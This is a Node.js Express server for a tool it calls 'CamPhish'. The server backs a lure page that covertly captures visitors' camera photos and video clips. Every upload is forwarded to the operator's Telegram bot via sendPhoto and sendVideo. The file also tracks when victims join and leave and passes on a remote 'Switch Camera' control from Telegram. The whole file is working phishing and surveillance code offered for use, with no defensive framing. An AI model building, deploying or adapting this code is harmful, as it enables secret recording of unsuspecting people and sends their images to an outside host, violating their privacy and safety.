const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();

const PORT = process.env.PORT || 8080;
const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;
const SESSION_KEY = process.env.SESSION_KEY || 'codexbd-camphish-session';

let sessionActive = true;
let lastHeartbeat = Date.now();
let userConnected = false;

let stats = {
    photoCount: 0,
    videoCount: 0,
    totalSent: 0
};

let eventQueue = [];
let eventSeq = 1;

function formatClockTime(date = new Date()) {
    return date.toTimeString().split(' ')[0]; // HH:MM:SS
}

function formatMinSec(totalSec) {
    const sec = Math.max(0, Math.floor(Number(totalSec) || 0));
    const mins = Math.floor(sec / 60);
    const remSec = sec % 60;
    return `${String(mins).padStart(2, '0')}m ${String(remSec).padStart(2, '0')}s`;
}

function pushTerminalEvent(event) {
    eventQueue.push({
        id: eventSeq++,
        time: formatClockTime(),
        photoCount: stats.photoCount,
        videoCount: stats.videoCount,
        totalSent: stats.totalSent,
        ...event
    });
    if (eventQueue.length > 300) {
        eventQueue = eventQueue.slice(-300);
    }
}

if (!BOT_TOKEN || !CHAT_ID) {
    console.warn('[WARNING] BOT_TOKEN or CHAT_ID is not set in Render Environment Variables.');
}

app.use(express.json({ limit: '50mb' }));
app.use(express.raw({ type: ['image/*', 'video/*', 'application/octet-stream'], limit: '50mb' }));
app.use(express.static(__dirname));

function authorizeSession(req) {
    const key = req.headers['x-session-key'] || req.query.key || (req.body && req.body.sessionKey);
    return key === SESSION_KEY;
}

function isTermuxSessionLive() {
    return sessionActive && (Date.now() - lastHeartbeat < 15000);
}

app.get('/api/videos', (req, res) => {
    fs.readdir(__dirname, (err, files) => {
        if (err) {
            return res.json({ ok: false, videos: [] });
        }
        const videos = files.filter(f => /\.(mp4|webm|ogg|mov)$/i.test(f));
        res.json({ ok: true, videos });
    });
});

app.post('/api/session', (req, res) => {
    if (!authorizeSession(req)) {
        return res.status(401).json({ ok: false, error: 'Unauthorized session key' });
    }

    const { action } = req.body || {};
    if (action === 'start' || action === 'heartbeat') {
        const wasInactive = !isTermuxSessionLive();
        sessionActive = true;
        lastHeartbeat = Date.now();
        if (wasInactive || action === 'start') {
            pushTerminalEvent({
                type: 'SESSION_ACTIVE',
                label: 'TERMUX_SESSION_ACTIVE',
                detail: `Signal: ${action.toUpperCase()}`
            });
        }
        return res.json({ ok: true, sessionActive: true, stats });
    }

    if (action === 'stop') {
        sessionActive = false;
        userConnected = false;
        pushTerminalEvent({
            type: 'SESSION_STOPPED',
            label: 'TERMUX_SESSION_CLOSED',
            detail: 'Telegram responses & uploads disabled'
        });
        return res.json({ ok: true, sessionActive: false, stats });
    }

    res.status(400).json({ ok: false, error: 'Invalid action' });
});

app.get('/api/events', (req, res) => {
    if (!authorizeSession(req)) {
        return res.status(401).json({ ok: false, error: 'Unauthorized' });
    }
    const sinceId = Number(req.query.since || 0);
    const events = eventQueue.filter(ev => ev.id > sinceId);
    res.json({
        ok: true,
        active: isTermuxSessionLive(),
        userConnected,
        stats,
        events
    });
});

app.get('/api/status', (req, res) => {
    const isAlive = sessionActive && (Date.now() - lastHeartbeat < 15000);
    res.json({ ok: true, active: isAlive });
});

app.post('/api/activity', async (req, res) => {
    const { state, reason, elapsedSec } = req.body || {};
    const durationLabel = formatMinSec(elapsedSec);

    if (state === 'joined') {
        userConnected = true;
        pushTerminalEvent({
            type: 'USER_JOINED',
            label: 'USER_ENTERED_STREAM',
            detail: `Stream active at ${durationLabel}`
        });
    } else if (state === 'left') {
        const wasConnected = userConnected;
        userConnected = false;
        pushTerminalEvent({
            type: 'USER_LEFT',
            label: 'USER_LEFT_LINK',
            detail: `${reason || 'Exited page'} | Session time: ${durationLabel}`
        });

        if (wasConnected && isTermuxSessionLive() && BOT_TOKEN && CHAT_ID) {
            fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: CHAT_ID,
                    text: `🚪 [CAMPHISH_LOG]: USER_LEFT_STREAM (${reason || 'exit'}) at ${formatClockTime()} | Active: ${durationLabel}`
                })
            }).catch(() => {});
        }
    }

    res.json({ ok: true, userConnected });
});

app.post('/api/notify', async (req, res) => {
    if (!isTermuxSessionLive()) {
        return res.status(423).json({ ok: false, error: 'Termux session is closed. Telegram response paused.' });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const { text, withControls } = req.body || {};
    const payload = {
        chat_id: CHAT_ID,
        text: text || '📟 [CAMPHISH_MONITOR_ACTIVE]'
    };

    if (withControls) {
        payload.reply_markup = {
            inline_keyboard: [[{ text: '🔄 Switch Camera', callback_data: 'switch_cam' }]]
        };
    }

    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await tgRes.json();
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('/api/updates', async (req, res) => {
    if (!isTermuxSessionLive()) {
        return res.json({ ok: true, result: [], paused: true });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const offset = req.query.offset || 0;
    try {
        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates?offset=${offset}&timeout=10`);
        const data = await tgRes.json();
        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.post('/api/upload/:type', async (req, res) => {
    if (!isTermuxSessionLive()) {
        return res.status(423).json({ ok: false, error: 'Termux session is closed. Upload blocked.' });
    }
    if (!BOT_TOKEN || !CHAT_ID) {
        return res.status(500).json({ ok: false, error: 'BOT_TOKEN or CHAT_ID missing in environment' });
    }

    const type = req.params.type === 'video' ? 'video' : 'photo';
    const endpoint = type === 'video' ? 'sendVideo' : 'sendPhoto';
    const filename = type === 'video' ? 'cx.mp4' : 'cx.jpg';
    const mimeType = type === 'video' ? 'video/mp4' : 'image/jpeg';
    const sizeBytes = req.body ? req.body.length : 0;

    const clipSec = Number(req.headers['x-clip-sec'] || (type === 'video' ? 7 : 0));
    const elapsedSec = Number(req.headers['x-elapsed-sec'] || 0);
    const clipDurationLabel = formatMinSec(clipSec);
    const elapsedLabel = formatMinSec(elapsedSec);

    if (!sizeBytes || sizeBytes < 50) {
        return res.status(400).json({ ok: false, error: 'Empty media payload' });
    }

    try {
        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        const fileBlob = new Blob([req.body], { type: mimeType });
        formData.append(type, fileBlob, filename);

        const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${endpoint}`, {
            method: 'POST',
            body: formData
        });
        const data = await tgRes.json();

        if (data.ok) {
            if (type === 'photo') {
                stats.photoCount += 1;
            } else {
                stats.videoCount += 1;
            }
            stats.totalSent += 1;
            userConnected = true;

            pushTerminalEvent({
                type: type === 'photo' ? 'PHOTO_SENT' : 'VIDEO_SENT',
                mediaType: type.toUpperCase(),
                countNumber: type === 'photo' ? stats.photoCount : stats.videoCount,
                durationLabel: type === 'video' ? clipDurationLabel : 'SNAPSHOT',
                elapsedLabel,
                sizeKb: (sizeBytes / 1024).toFixed(1)
            });
        }

        res.json(data);
    } catch (err) {
        res.status(500).json({ ok: false, error: err.message });
    }
});

app.get('*', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`CamPhish Server running on port ${PORT}`);
});
